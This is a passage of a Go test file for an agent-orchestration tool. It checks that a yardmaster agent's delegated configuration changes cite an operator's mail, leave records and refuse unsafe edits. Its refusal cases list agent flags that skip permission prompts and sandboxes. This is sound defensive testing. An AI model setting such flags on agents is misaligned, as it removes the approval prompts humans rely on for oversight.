package store_test

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"yardr.dev/yardr/internal/agents"
	"yardr.dev/yardr/internal/store"
)

// delegationYard is operatorYard with delegation switched on, the group
// builders, the paused group spare that alone runs codex, the depot shed and a
// directory under the yard's home, and the operator jo's mail to the
// yardmaster that a delegated run cites.
type delegationYard struct {
	api  store.API
	own  *store.Store
	ctx  context.Context
	mail uint64
	dir  string
}

func newDelegationYard(t *testing.T) *delegationYard {
	t.Helper()
	api, own := operatorYard(t)
	y := &delegationYard{api: api, own: own, ctx: context.Background(), dir: filepath.Join(own.HomeDir(), "work")}
	if err := os.MkdirAll(y.dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := api.SetSetting(y.ctx, store.DelegationSetting, "true", "jo"); err != nil {
		t.Fatal(err)
	}
	if err := api.PutGroup(y.ctx, store.Group{Name: "builders", Runner: "herdr", Config: map[string]any{"kind": "claude", "model": "sonnet"}}, "jo"); err != nil {
		t.Fatal(err)
	}
	if err := api.PutGroup(y.ctx, store.Group{Name: "spare", Runner: "herdr", Config: map[string]any{"kind": "codex"}}, "jo"); err != nil {
		t.Fatal(err)
	}
	if err := api.PutDepot(y.ctx, store.Depot{Name: "shed", Path: t.TempDir(), Base: "origin/main", Test: "make test"}, "jo"); err != nil {
		t.Fatal(err)
	}
	for file, decl := range map[string]string{"pushover.yaml": sourceFile, "linear.yaml": hookedSource} {
		if _, err := api.PutSource(y.ctx, file, decl, "jo"); err != nil {
			t.Fatal(err)
		}
	}
	y.mail = y.mailFrom(t, "jo", "yardmaster")
	return y
}

// hookedSource declares a source whose deliveries a hook takes, signed
// with a secret from a file.
const hookedSource = `name: linear
base: https://api.linear.app
credential: { env: LINEAR_API_KEY }
hook:
  verify:
    scheme: hmac-sha256
    signed: body
    signature: { header: Linear-Signature, encoding: hex }
    delivery: { header: Linear-Delivery }
  bodies: unique
  normalize: [linear/normalize]
  keys: [team]
calls:
  viewer: { kind: read, request: { method: GET, path: /viewer } }
`

// mailFrom sends one local mail and answers its seq.
func (y *delegationYard) mailFrom(t *testing.T, from, to string) uint64 {
	t.Helper()
	if err := y.api.Mail(y.ctx, to, "please shape the yard", from); err != nil {
		t.Fatal(err)
	}
	head, err := y.api.Head(y.ctx)
	if err != nil {
		t.Fatal(err)
	}
	return head
}

// shedRepo makes the depot shed's directory a repository whose branch main and
// whose origin/main are two commits with one .yardr/ between them, and answers
// its path. A branch of a bead and an origin/trunk stand beside them.
func (y *delegationYard) shedRepo(t *testing.T) string {
	t.Helper()
	d, err := y.api.GetDepot(y.ctx, "shed")
	if err != nil {
		t.Fatal(err)
	}
	runGit(t, d.Path, "init", "-q", "-b", "main")
	commitFiles(t, d.Path, map[string]string{".yardr/test": "make test\n"})
	for _, ref := range []string{"refs/remotes/origin/main", "refs/remotes/origin/trunk", "refs/heads/yard/shed-1"} {
		runGit(t, d.Path, "update-ref", ref, "HEAD")
	}
	commitFiles(t, d.Path, map[string]string{"README.md": "ahead of origin\n"})
	return d.Path
}

// logEvent logs an event of kind by jo, as a door of the yard would, and
// answers its seq: a mail carrying a mark no local mail of a test's could.
func (y *delegationYard) logEvent(t *testing.T, kind string, data map[string]any) uint64 {
	t.Helper()
	if err := y.own.LogEvent(y.ctx, "", kind, "jo", data); err != nil {
		t.Fatal(err)
	}
	head, err := y.api.Head(y.ctx)
	if err != nil {
		t.Fatal(err)
	}
	return head
}

// askWeight is the weight the ask seq on bead was stored with.
func (y *delegationYard) askWeight(t *testing.T, bead string, seq uint64) []store.AskWeight {
	t.Helper()
	notes, err := y.api.Notes(y.ctx, bead)
	if err != nil {
		t.Fatal(err)
	}
	for _, n := range notes {
		if n.Seq == seq && n.Kind == store.NoteAsk {
			a, err := store.ParseAsk(n)
			if err != nil {
				t.Fatal(err)
			}
			return a.Weight
		}
	}
	t.Fatalf("no ask %d on %s", seq, bead)
	return nil
}

// as is ctx carrying a delegated run for jo on mail.
func (y *delegationYard) as(mail uint64, command string) context.Context {
	return store.WithDelegation(y.ctx, store.DelegatedCall{For: "jo", Mail: mail, Command: command})
}

// latestRecord is the newest delegated record as jo reads it, by the id
// the newest mail to jo names.
func (y *delegationYard) latestRecord(t *testing.T) *store.Delegation {
	t.Helper()
	for id := uint64(64); id > 0; id-- {
		if d, err := y.api.Delegation(y.ctx, id, "jo"); err == nil {
			return d
		}
	}
	t.Fatal("no delegated record")
	return nil
}

// body is the body of the delegated record id as jo reads it, from its
// blob: where a pack apply's always stands, however small, so a record
// with none fails the test.
func (y *delegationYard) body(t *testing.T, id uint64) store.DelegatedBody {
	t.Helper()
	body, err := y.api.DelegationBlob(y.ctx, id, "jo")
	if err != nil {
		t.Fatal(err)
	}
	return *body
}

// The delegated commands of the design's 3.2 each run from the yardmaster
// for the operator on their cited mail, and each leaves its record, a
// journal pointer naming the record's id alone and a mail to the operator
// naming the record, while the change's own event carries the keys a
// terminal's run of it carries and no more.
func TestDelegatedRuns(t *testing.T) {
	t.Parallel()
	accept, _ := agents.Preset("claude", "accept edits")
	cases := []struct {
		name, command, of string
		run               func(y *delegationYard, ctx context.Context) error
		event             string
	}{
		{"group set of model, worktrees and preset args", "yardr group set builders model=opus worktrees=~/work preset=accept-edits", "group builders",
			func(y *delegationYard, ctx context.Context) error {
				_, err := y.api.SetGroup(ctx, "builders", store.GroupEdit{Set: map[string]any{"model": "opus", "worktrees": y.dir, "args": accept.Args}}, "yardmaster")
				return err
			}, "group_set"},
		{"group add", "yardr group add reviewers --runner herdr --set kind=codex --set model=opus", "group reviewers",
			func(y *delegationYard, ctx context.Context) error {
				return y.api.PutGroup(ctx, store.Group{Name: "reviewers", Runner: "herdr", Limit: 1, Config: map[string]any{"kind": "codex", "model": "opus", "worktrees": y.dir}}, "yardmaster")
			}, "group_set"},
		{"group runner change taking-back a peer group", "yardr group add reviewers --runner herdr --set kind=claude", "group reviewers",
			func(y *delegationYard, ctx context.Context) error {
				if _, err := y.api.GetGroup(y.ctx, "reviewers"); errors.Is(err, store.ErrNotFound) {
					if _, err := y.api.AllowPeer(y.ctx, "north", store.PeerAllow{Send: []string{store.PeerBead}}, "jo"); err != nil {
						return err
					}
					if err := y.api.PutGroup(y.ctx, store.Group{Name: "reviewers", Runner: store.PeerRunner, Limit: 7, Config: map[string]any{"peer": "north"}}, "jo"); err != nil {
						return err
					}
				} else if err != nil {
					return err
				}
				return y.api.PutGroup(ctx, store.Group{Name: "reviewers", Runner: "herdr", Limit: 1, Config: map[string]any{"kind": "claude"}}, "yardmaster")
			}, "group_set"},
		{"crew set of kind, model and preset args", "yardr crew set clerk kind=claude model=opus preset=accept-edits", "crew member clerk",
			func(y *delegationYard, ctx context.Context) error {
				r, err := y.api.GetCrew(y.ctx, "clerk")
				if err != nil {
					return err
				}
				r.Config = map[string]any{"kind": "claude", "model": "opus", "args": accept.Args}
				_, err = y.api.PutCrew(ctx, *r, "yardmaster")
				return err
			}, "crew_defined"},
		{"depot base", "yardr depot base shed main", "depot shed",
			func(y *delegationYard, ctx context.Context) error {
				d, err := y.api.GetDepot(y.ctx, "shed")
				if err != nil {
					return err
				}
				d.Base = "main"
				return y.api.PutDepot(ctx, *d, "yardmaster")
			}, "depot_updated"},
		{"user set notify=", "yardr user set jo notify=pushover", "user jo",
			func(y *delegationYard, ctx context.Context) error {
				_, err := y.api.SetUser(ctx, "jo", map[string]string{store.UserNotify: "pushover"}, "yardmaster")
				return err
			}, "user_set"},
		{"hook add in the safe shape", "yardr hook add tracker --source token", "hook tracker",
			func(y *delegationYard, ctx context.Context) error {
				_, err := y.api.PutHook(ctx, store.Hook{Name: "tracker", Source: "token", SecretFile: store.HookSecretFile(y.own.HomeDir(), "tracker")}, "yardmaster")
				return err
			}, "hook_added"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			y := newDelegationYard(t)
			if c.name == "depot base" {
				y.shedRepo(t)
			}
			// Without the delegation each defining command refuses the
			// yardmaster as before.
			if err := c.run(y, y.ctx); err == nil {
				t.Fatalf("without a delegation the yardmaster ran %s", c.name)
			}
			if err := c.run(y, y.as(y.mail, c.command)); err != nil {
				t.Fatalf("delegated %s: %v", c.name, err)
			}
			rec := y.latestRecord(t)
			if rec.For != "jo" || rec.Yardmaster != "yardmaster" || rec.Mail != y.mail || rec.Of != c.of || rec.Command != c.command {
				t.Errorf("record = %+v, want for jo on mail %d of %s with the command whole", rec, y.mail, c.of)
			}
			if rec.Back == "" || len(rec.Changes) == 0 {
				t.Errorf("record holds no before-values or no taking-back: %+v", rec)
			}
			if c.name == "group runner change taking-back a peer group" && !strings.Contains(rec.Back, "--set 'peer=north'") {
				t.Errorf("the peer is missing from the taking-back command: %q", rec.Back)
			}
			// A hook is taken back by its hook rm card, which only the
			// operator approves, not by a terminal's command: the way back a
			// hosted operator has.
			const hookBack = `the hook rm card, approved by the operator: yardr bead ask <bead> - with R: hook rm tracker on stdin`
			isHook := c.name == "hook add in the safe shape"
			if isHook && rec.Back != hookBack {
				t.Errorf("hook add's taking-back = %q, want %q", rec.Back, hookBack)
			}
			// The journal's pointer names the record and nothing the run
			// carried.
			ym, err := y.api.GetCrew(y.ctx, "yardmaster")
			if err != nil {
				t.Fatal(err)
			}
			notes, err := y.api.Notes(y.ctx, ym.Journal)
			if err != nil || len(notes) == 0 {
				t.Fatalf("journal notes = %v, %v", notes, err)
			}
			pointer := notes[len(notes)-1].Text
			if !strings.Contains(pointer, "yardmaster for jo") || !strings.Contains(pointer, "record "+itoa(rec.ID)) || strings.Contains(pointer, c.command) || strings.Contains(pointer, itoa(y.mail)+" ") {
				t.Errorf("journal pointer = %q, want only the record's id under yardmaster for jo", pointer)
			}
			// The operator is mailed the telling, naming the record and the
			// cited mail.
			evs, err := y.api.Events(y.ctx, "", 50)
			if err != nil {
				t.Fatal(err)
			}
			var told bool
			var telling string
			var change *store.Event
			for i, e := range evs {
				if e.Kind == "mail" && e.Actor == "yard" && store.MailReceiver(e) == "jo" {
					telling, _ = e.Data["text"].(string)
					told = strings.Contains(telling, "record "+itoa(rec.ID)) && strings.Contains(telling, "your mail "+itoa(y.mail))
				}
				if e.Kind == c.event {
					change = &evs[i]
				}
			}
			if !told {
				t.Errorf("no mail to jo names record %d and mail %d", rec.ID, y.mail)
			}
			if isHook && !strings.Contains(telling, "taken back by: "+hookBack) {
				t.Errorf("the telling = %q, want it to name the hook rm card as the way back", telling)
			}
			if change == nil {
				t.Fatalf("no %s event", c.event)
			}
			for k := range change.Data {
				if strings.Contains(k, "delegat") || k == "for" || k == "mail" || k == "command" {
					t.Errorf("the change's event carries %s: %v", k, change.Data)
				}
			}
		})
	}
	t.Run("depot base restrictions", delegatedDepotBaseCases)
	t.Run("kind restrictions", delegatedKindCases)
}

func itoa(n uint64) string { return strconv.FormatUint(n, 10) }

// A delegated run moves a depot's base to its twin alone, from origin/main to
// main and back, where the two hold one .yardr/ and no other ref takes the
// name; each move leaves its record, and what is refused writes nothing.
func delegatedDepotBaseCases(t *testing.T) {
	t.Helper()
	y := newDelegationYard(t)
	repo := y.shedRepo(t)
	base := func(name, base string) error {
		d, err := y.api.GetDepot(y.ctx, name)
		if err != nil {
			t.Fatal(err)
		}
		d.Base = base
		return y.api.PutDepot(y.as(y.mail, "yardr depot base "+name+" "+base), *d, "yardmaster")
	}
	good := runGit(t, repo, "rev-parse", "main")
	other := commitFiles(t, repo, map[string]string{".yardr/test": "true\n"})
	runGit(t, repo, "update-ref", "refs/heads/main", good)
	if err := y.api.PutDepot(y.ctx, store.Depot{Name: "bare", Path: repo}, "jo"); err != nil {
		t.Fatal(err)
	}
	for _, c := range []struct {
		name, depot, to, want string
		ref, at               string // moved to at while the case runs, and put back
	}{
		{name: "another branch of origin", depot: "shed", to: "origin/trunk", want: "origin/trunk is not main"},
		{name: "a bead's branch", depot: "shed", to: "yard/shed-1", want: "yard/shed-1 is not main"},
		{name: "no base", depot: "shed", to: "", want: "no base is not main"},
		{name: "a depot with no base", depot: "bare", to: "main", want: "it has no base"},
		{name: "a main of other rules", depot: "shed", to: "main", want: "the .yardr/ of main differs from that of origin/main", ref: "refs/heads/main", at: other},
		{name: "a local branch that shadows origin's", depot: "shed", to: "main", want: "a local branch named origin/main", ref: "refs/heads/origin/main", at: good},
		{name: "a tag that shadows the branch", depot: "shed", to: "main", want: "another ref named main", ref: "refs/tags/main", at: other},
	} {
		if c.ref != "" {
			runGit(t, repo, "update-ref", c.ref, c.at)
		}
		if err := base(c.depot, c.to); err == nil || !strings.Contains(err.Error(), c.want) || !strings.Contains(err.Error(), "(R: depot base "+c.depot+" <branch>)") {
			t.Errorf("%s: err = %v, want %q and the card", c.name, err, c.want)
		}
		switch c.ref {
		case "":
		case "refs/heads/main":
			runGit(t, repo, "update-ref", c.ref, good)
		default:
			runGit(t, repo, "update-ref", "-d", c.ref)
		}
	}
	if d, err := y.api.GetDepot(y.ctx, "shed"); err != nil || d.Base != "origin/main" {
		t.Errorf("after the refusals shed = %+v, %v; want origin/main still", d, err)
	}
	if _, err := y.api.Delegation(y.ctx, 1, "jo"); !errors.Is(err, store.ErrNotFound) {
		t.Errorf("a refused run left a record: %v", err)
	}
	for _, c := range []struct{ to, back string }{{"main", "origin/main"}, {"origin/main", "main"}} {
		if err := base("shed", c.to); err != nil {
			t.Fatalf("to %s: %v", c.to, err)
		}
		if rec := y.latestRecord(t); rec.Back != "yardr depot base shed "+c.back || rec.Changes[0].Is != c.to {
			t.Errorf("the record of the move to %s = %+v, want it taken back to %s", c.to, rec, c.back)
		}
	}
	// main as the base refuses an origin/main a local branch stands before.
	if err := base("shed", "main"); err != nil {
		t.Fatal(err)
	}
	runGit(t, repo, "update-ref", "refs/heads/origin/main", good)
	if err := base("shed", "origin/main"); err == nil || !strings.Contains(err.Error(), "a local branch named origin/main") {
		t.Errorf("to an origin/main that is a local branch: %v", err)
	}
	runGit(t, repo, "update-ref", "-d", "refs/heads/origin/main")
	// Two branches with no .yardr/ hold the same rules: none.
	plain := gitRepo(t, map[string]string{"README.md": "no rules\n"})
	runGit(t, plain, "update-ref", "refs/remotes/origin/main", "HEAD")
	if err := y.api.PutDepot(y.ctx, store.Depot{Name: "plain", Path: plain, Base: "main"}, "jo"); err != nil {
		t.Fatal(err)
	}
	if err := base("plain", "origin/main"); err != nil {
		t.Errorf("between two branches with no .yardr/: %v", err)
	}
}

// A delegated run gives a group or a crew member a kind only where another one
// runs it already on the machine's own login: a kind yardr knows and nothing
// here runs, and one that only a group with a login of its own runs, are each
// refused with no record, and so is another kind for a group with such a
// login. A kind the yardmaster alone runs passes, and an unset kind is read as
// the yard's default.
func delegatedKindCases(t *testing.T) {
	t.Helper()
	y := newDelegationYard(t)
	ctx := y.as(y.mail, "")
	for _, g := range []store.Group{
		{Name: "keyed", Config: map[string]any{"kind": "kimi", "env_file": filepath.Join(y.dir, "kimi.env")}},
		{Name: "adas", Config: map[string]any{"kind": "opencode", "login_for": "ada"}},
		{Name: "own", Config: map[string]any{"kind": "claude", "login_for": "ada"}},
	} {
		g.Runner = "herdr"
		if err := y.api.PutGroup(y.ctx, g, "jo"); err != nil {
			t.Fatal(err)
		}
	}
	add := func(config map[string]any) error {
		return y.api.PutGroup(ctx, store.Group{Name: "reviewers", Runner: "herdr", Limit: 1, Config: config}, "yardmaster")
	}
	set := func(group, kind string) error {
		_, err := y.api.SetGroup(ctx, group, store.GroupEdit{Set: map[string]any{"kind": kind, "model": "opus"}}, "yardmaster")
		return err
	}
	crew := func(ctx context.Context, name, kind, actor string) error {
		r, err := y.api.GetCrew(y.ctx, name)
		if err != nil {
			t.Fatal(err)
		}
		r.Config = map[string]any{"kind": kind}
		_, err = y.api.PutCrew(ctx, *r, actor)
		return err
	}
	for name, err := range map[string]error{
		"group add of a kind nothing runs":          add(map[string]any{"kind": "pi"}),
		"group add of a kind an env_file runs":      add(map[string]any{"kind": "kimi"}),
		"group add of a kind a user's login runs":   add(map[string]any{"kind": "opencode"}),
		"group set of a kind nothing runs":          set("builders", "pi"),
		"group set of a kind an env_file runs":      set("builders", "kimi"),
		"group set of a kind a user's login runs":   set("builders", "opencode"),
		"crew set of a kind nothing runs":           crew(ctx, "clerk", "pi", "yardmaster"),
		"crew set of a kind an env_file runs":       crew(ctx, "clerk", "kimi", "yardmaster"),
		"crew set of a kind a user's login runs":    crew(ctx, "clerk", "opencode", "yardmaster"),
		"group set of a kind on a login of its own": set("own", "codex"),
	} {
		if err == nil || !strings.Contains(err.Error(), "propose it on a card") {
			t.Errorf("%s: %v", name, err)
		}
	}
	if _, err := y.api.Delegation(y.ctx, 1, "jo"); !errors.Is(err, store.ErrNotFound) {
		t.Errorf("a refused run left a record: %v", err)
	}
	if err := crew(y.ctx, "yardmaster", "pi", "jo"); err != nil {
		t.Fatal(err)
	}
	if err := set("builders", "pi"); err != nil {
		t.Errorf("a kind the yardmaster runs: %v", err)
	}
	// Nothing runs the default the operator now names, which a group with no
	// kind of its own would start.
	if err := y.api.SetSetting(y.ctx, store.DefaultKindSetting, "grok", "jo"); err != nil {
		t.Fatal(err)
	}
	if err := crew(y.ctx, "clerk", "claude", "jo"); err != nil {
		t.Fatal(err)
	}
	if err := add(nil); err == nil || !strings.Contains(err.Error(), "runs grok") {
		t.Errorf("a new group on a default nothing runs: %v", err)
	}
}

// The leg carries a group's effort, set beside a model or on a new group and
// taken away again, and each record's way back is what stood before.
func TestDelegatedEffort(t *testing.T) {
	t.Parallel()
	y := newDelegationYard(t)
	set := func(ctx context.Context, edit store.GroupEdit) error {
		_, err := y.api.SetGroup(ctx, "builders", edit, "yardmaster")
		return err
	}
	for _, step := range []struct {
		name   string
		edit   store.GroupEdit
		effort any
		back   string
	}{
		{"set beside a model", store.GroupEdit{Set: map[string]any{"model": "opus", "effort": "high"}}, "high", "yardr group set builders --unset effort 'model=sonnet'"},
		{"changed", store.GroupEdit{Set: map[string]any{"effort": "max"}}, "max", "yardr group set builders 'effort=high'"},
		{"taken away", store.GroupEdit{Unset: []string{"effort"}}, nil, "yardr group set builders 'effort=max'"},
	} {
		if err := set(y.ctx, step.edit); err == nil || !strings.Contains(err.Error(), "change effort on group builders") {
			t.Errorf("%s with no mail cited: err = %v", step.name, err)
		}
		if err := set(y.as(y.mail, ""), step.edit); err != nil {
			t.Fatalf("%s: %v", step.name, err)
		}
		g, err := y.api.GetGroup(y.ctx, "builders")
		if err != nil {
			t.Fatal(err)
		}
		if g.Config["effort"] != step.effort {
			t.Errorf("%s: effort = %v, want %v", step.name, g.Config["effort"], step.effort)
		}
		if rec := y.latestRecord(t); rec.Back != step.back {
			t.Errorf("%s: taken back by %q, want %q", step.name, rec.Back, step.back)
		}
	}
	if err := y.api.PutGroup(y.as(y.mail, ""), store.Group{Name: "reviewers", Runner: "herdr", Limit: 1, Config: map[string]any{"kind": "claude", "effort": "low"}}, "yardmaster"); err != nil {
		t.Errorf("a new group with an effort: %v", err)
	}
}

// The command a delegated run carries is the caller's words, which a
// caller of the socket writes as it likes. The telling names the keys the
// store read as changed beside them, so a command that says less than ran
// does not hide what ran from the operator it tells.
func TestDelegatedMailNamesChangedKeys(t *testing.T) {
	t.Parallel()
	y := newDelegationYard(t)
	accept, _ := agents.Preset("claude", "accept edits")
	ctx := y.as(y.mail, "yardr group set builders model=opus")
	if _, err := y.api.SetGroup(ctx, "builders", store.GroupEdit{Set: map[string]any{"model": "opus", "args": accept.Args}}, "yardmaster"); err != nil {
		t.Fatal(err)
	}
	evs, err := y.api.Events(y.ctx, "", 50)
	if err != nil {
		t.Fatal(err)
	}
	var text string
	for _, e := range evs {
		if e.Kind == "mail" && e.Actor == "yard" && store.MailReceiver(e) == "jo" {
			text, _ = e.Data["text"].(string)
		}
	}
	if !strings.Contains(text, "changed: group builders (args, model)") {
		t.Errorf("telling = %q, want the keys the store read as changed", text)
	}
}

// A delegated run is made only on an operator's own local mail to the
// yardmaster, checked in the write: each citation that fails refuses the
// run whole, and nothing is written.
func TestDelegatedCitation(t *testing.T) {
	t.Parallel()
	y := newDelegationYard(t)
	fromMember := y.mailFrom(t, "ada", "yardmaster")
	toClerk := y.mailFrom(t, "jo", "clerk")
	notMail := y.logEvent(t, "note", map[string]any{"to": "yardmaster"})
	marked := map[string]uint64{}
	for _, mark := range []string{"from_peer", "from_peer_unlinked", "as", "timer", "from_bead"} {
		marked[mark] = y.logEvent(t, "mail", map[string]any{"to": "yardmaster", "text": "do it", mark: "north"})
	}
	cases := map[string]struct {
		d    store.DelegatedCall
		want string
	}{
		"no mail cited":              {store.DelegatedCall{For: "jo"}, "cites the mail of jo's"},
		"a seq that is no event":     {store.DelegatedCall{For: "jo", Mail: 999999}, "has no event 999999"},
		"a seq that is no mail":      {store.DelegatedCall{For: "jo", Mail: notMail}, "a note event, not mail"},
		"for a member":               {store.DelegatedCall{For: "ada", Mail: fromMember}, "ada holds no operator role"},
		"mail from a member":         {store.DelegatedCall{For: "jo", Mail: fromMember}, "is from ada, not from jo"},
		"mail to another":            {store.DelegatedCall{For: "jo", Mail: toClerk}, "not mail to the yardmaster"},
		"mail from another yard":     {store.DelegatedCall{For: "jo", Mail: marked["from_peer"]}, "carries from_peer"},
		"mail from an unlinked peer": {store.DelegatedCall{For: "jo", Mail: marked["from_peer_unlinked"]}, "carries from_peer_unlinked"},
		"mail trusted as a user":     {store.DelegatedCall{For: "jo", Mail: marked["as"]}, "carries as"},
		"a timer's mail":             {store.DelegatedCall{For: "jo", Mail: marked["timer"]}, "carries timer"},
		"a bead's session's mail":    {store.DelegatedCall{For: "jo", Mail: marked["from_bead"]}, "carries from_bead"},
	}
	for name, c := range cases {
		ctx := store.WithDelegation(y.ctx, c.d)
		_, err := y.api.SetGroup(ctx, "builders", store.GroupEdit{Set: map[string]any{"kind": "codex"}}, "yardmaster")
		if err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: err = %v, want %q", name, err, c.want)
		}
	}
	modelCtx := store.WithDelegation(y.ctx, store.DelegatedCall{For: "jo", Mail: marked["from_peer_unlinked"]})
	_, err := y.api.SetGroup(modelCtx, "builders", store.GroupEdit{Set: map[string]any{"model": "opus"}}, "yardmaster")
	if err == nil || !strings.Contains(err.Error(), "carries from_peer_unlinked") {
		t.Errorf("a model-only delegated write with an unlinked-peer citation: %v", err)
	}
	// A delegation from anyone but the yardmaster refuses too: the clerk,
	// and the operator at a terminal naming themselves.
	for _, actor := range []string{"clerk", "jo"} {
		_, err := y.api.SetGroup(y.as(y.mail, ""), "builders", store.GroupEdit{Set: map[string]any{"kind": "codex"}}, actor)
		if err == nil || !strings.Contains(err.Error(), "is the yardmaster's (yardmaster) alone") {
			t.Errorf("a delegation by %s: err = %v", actor, err)
		}
	}
	g, err := y.api.GetGroup(y.ctx, "builders")
	if err != nil || g.Config["kind"] != "claude" {
		t.Errorf("after the refusals builders = %+v, %v; want kind claude still", g, err)
	}
	if _, err := y.api.Delegation(y.ctx, 1, "jo"); !errors.Is(err, store.ErrNotFound) {
		t.Errorf("a refused run left a record: %v", err)
	}
	// A mail a device wrote is its user's word, marked "via" the device and
	// with none of the marks above, so a stolen device's mail opens a run as
	// the operator's own does. docs/users.md says so in its stolen-device
	// table, and a check that refused "via" would make that wrong.
	byDevice := y.logEvent(t, "mail", map[string]any{"to": "yardmaster", "text": "do it", "via": "phone"})
	if _, err := y.api.SetGroup(y.as(byDevice, ""), "builders", store.GroupEdit{Set: map[string]any{"model": "opus"}}, "yardmaster"); err != nil {
		t.Errorf("a delegated run citing a mail written via a device: %v", err)
	}
}

// With the switch off, or unset on a yard that is not hosted, a delegated
// call opens no leg: each command refuses the yardmaster in the words it
// refuses without one. Unset on a hosted yard, it reads on, as mail; the
// values true, mail and timed are on, whatever the step, and true and false
// read as mail and off. Any other value is refused with the five it takes.
func TestDelegationSwitch(t *testing.T) {
	t.Parallel()
	y := newDelegationYard(t)
	set := func(ctx context.Context, kind string) error {
		_, err := y.api.SetGroup(ctx, "builders", store.GroupEdit{Set: map[string]any{"kind": kind}}, "yardmaster")
		return err
	}
	today := set(y.ctx, "codex")
	if today == nil {
		t.Fatal("the yardmaster changed a group's kind with no delegation")
	}
	for _, value := range []string{"false", "off", ""} {
		if err := y.api.SetSetting(y.ctx, store.DelegationSetting, value, "jo"); err != nil {
			t.Fatal(err)
		}
		if err := set(y.as(y.mail, ""), "codex"); err == nil || err.Error() != today.Error() {
			t.Errorf("switch %q: err = %v, want today's %q", value, err, today)
		}
	}
	if err := y.api.SetSetting(y.ctx, store.HostedSetting, "true", "jo"); err != nil {
		t.Fatal(err)
	}
	if err := set(y.as(y.mail, ""), "codex"); err != nil {
		t.Errorf("unset on a hosted yard, delegation reads on: %v", err)
	}
	// Stored as typed, and on at every step above off: each value opens the
	// leg, the kind changing back and forth so that no call is a no-op.
	for i, value := range []string{"true", "mail", "timed"} {
		if err := y.api.SetSetting(y.ctx, store.DelegationSetting, value, "jo"); err != nil {
			t.Fatal(err)
		}
		if got, err := y.api.Settings(y.ctx); err != nil || got[store.DelegationSetting] != value {
			t.Fatalf("after setting %q the switch reads %q, %v", value, got[store.DelegationSetting], err)
		}
		if err := set(y.as(y.mail, ""), []string{"claude", "codex"}[i%2]); err != nil {
			t.Errorf("switch %q: the delegated call is refused: %v", value, err)
		}
	}
	// A hosted yard whose operator said off, in either word, reads off.
	for _, value := range []string{"off", "false"} {
		if err := y.api.SetSetting(y.ctx, store.DelegationSetting, value, "jo"); err != nil {
			t.Fatal(err)
		}
		if err := set(y.as(y.mail, ""), "codex"); err == nil || err.Error() != today.Error() {
			t.Errorf("a hosted yard with the switch %q: err = %v, want today's %q", value, err, today)
		}
	}
	err := y.api.SetSetting(y.ctx, store.DelegationSetting, "sometimes", "jo")
	for _, value := range []string{"off", "mail", "timed", "true", "false"} {
		if err == nil || !strings.Contains(err.Error(), value) {
			t.Errorf("an unknown value is refused as %v, which lacks %q", err, value)
		}
	}
}

// What the leg does not carry refuses it in today's words, or in the
// leg's where a value is held: free args, env_file, env_command, prompt,
// cmd, any of them beside an effort, the exec runner, a key the list names
// not, the yardmaster's own entry, a new crew member, the switch itself, and
// a hook add with an effectful field or a secret file of the caller's, each
// naming its flag.
func TestDelegatedRefusals(t *testing.T) {
	t.Parallel()
	y := newDelegationYard(t)
	ctx := y.as(y.mail, "")
	setGroup := func(set map[string]any) error {
		_, err := y.api.SetGroup(ctx, "builders", store.GroupEdit{Set: set}, "yardmaster")
		return err
	}
	setCrew := func(name string, cfg map[string]any) error {
		r, err := y.api.GetCrew(y.ctx, name)
		if err != nil {
			return err
		}
		r.Config = cfg
		_, err = y.api.PutCrew(ctx, *r, "yardmaster")
		return err
	}
	hookAdd := func(h store.Hook) error {
		h.Source = "token"
		if h.SecretFile == "" {
			h.SecretFile = store.HookSecretFile(y.own.HomeDir(), h.Name)
		}
		_, err := y.api.PutHook(ctx, h, "yardmaster")
		return err
	}
	secret := filepath.Join(t.TempDir(), "mine.secret")
	cases := map[string]struct {
		run  func() error
		want string
	}{
		"free args":      {func() error { return setGroup(map[string]any{"args": []any{"--yolo"}}) }, "never carries free args"},
		"group env_file": {func() error { return setGroup(map[string]any{"env_file": "/x.env"}) }, "change env_file on group builders"},
		"group prompt":   {func() error { return setGroup(map[string]any{"prompt": "/roles/b.md"}) }, "change prompt on group builders"},
		"group cmd":      {func() error { return setGroup(map[string]any{"cmd": "make"}) }, "change cmd on group builders"},
		// An effort the leg carries opens nothing beside it, and no level
		// its kind lacks.
		"effort beside a prompt": {func() error { return setGroup(map[string]any{"effort": "max", "prompt": "/roles/b.md"}) }, "change prompt on group builders"},
		"effort beside a cmd":    {func() error { return setGroup(map[string]any{"effort": "max", "cmd": "make"}) }, "change cmd on group builders"},
		"effort beside a bypass preset": {func() error {
			return setGroup(map[string]any{"effort": "max", "args": []any{"--dangerously-skip-permissions"}})
		}, "preset bypass skips the agent's permission prompts"},
		"effort of no level":  {func() error { return setGroup(map[string]any{"effort": "huge"}) }, `effort "huge" is no level claude takes`},
		"effort as free args": {func() error { return setGroup(map[string]any{"args": []any{"--effort", "max"}}) }, "never carries free args"},
		"worktrees outside":   {func() error { return setGroup(map[string]any{"worktrees": t.TempDir()}) }, "outside the yard's known places"},
		"crew env_command":    {func() error { return setCrew("clerk", map[string]any{"env_command": "pass x"}) }, "change env_command on crew member clerk"},
		"crew prompt":         {func() error { return setCrew("clerk", map[string]any{"prompt": "/roles/c.md"}) }, "change prompt on crew member clerk"},
		"crew free args":      {func() error { return setCrew("clerk", map[string]any{"kind": "claude", "args": []any{"--x"}}) }, "never carries free args"},
		"group bypass preset": {func() error { return setGroup(map[string]any{"args": []any{"--dangerously-skip-permissions"}}) }, "preset bypass skips the agent's permission prompts"},
		"crew bypass preset": {func() error {
			return setCrew("clerk", map[string]any{"kind": "codex", "args": []any{"--dangerously-bypass-approvals-and-sandbox"}})
		}, "preset bypass skips the agent's permission prompts"},
		"group kimi auto preset": {func() error {
			return setGroup(map[string]any{"kind": "kimi", "args": []any{"--auto"}})
		}, "preset auto skips the agent's permission prompts"},
		// The leg carries a model, and one that reads as a flag is a free arg
		// by another name.
		"group model that is a flag":          {func() error { return setGroup(map[string]any{"model": "--dangerously-skip-permissions"}) }, `group builders: model "--dangerously-skip-permissions" is no model name`},
		"crew model that is a flag":           {func() error { return setCrew("clerk", map[string]any{"model": "--x"}) }, `crew member clerk: model "--x" is no model name`},
		"crew fallback_model that is a flag":  {func() error { return setCrew("clerk", map[string]any{"fallback_model": "--x"}) }, `crew member clerk: fallback_model "--x" is no model name`},
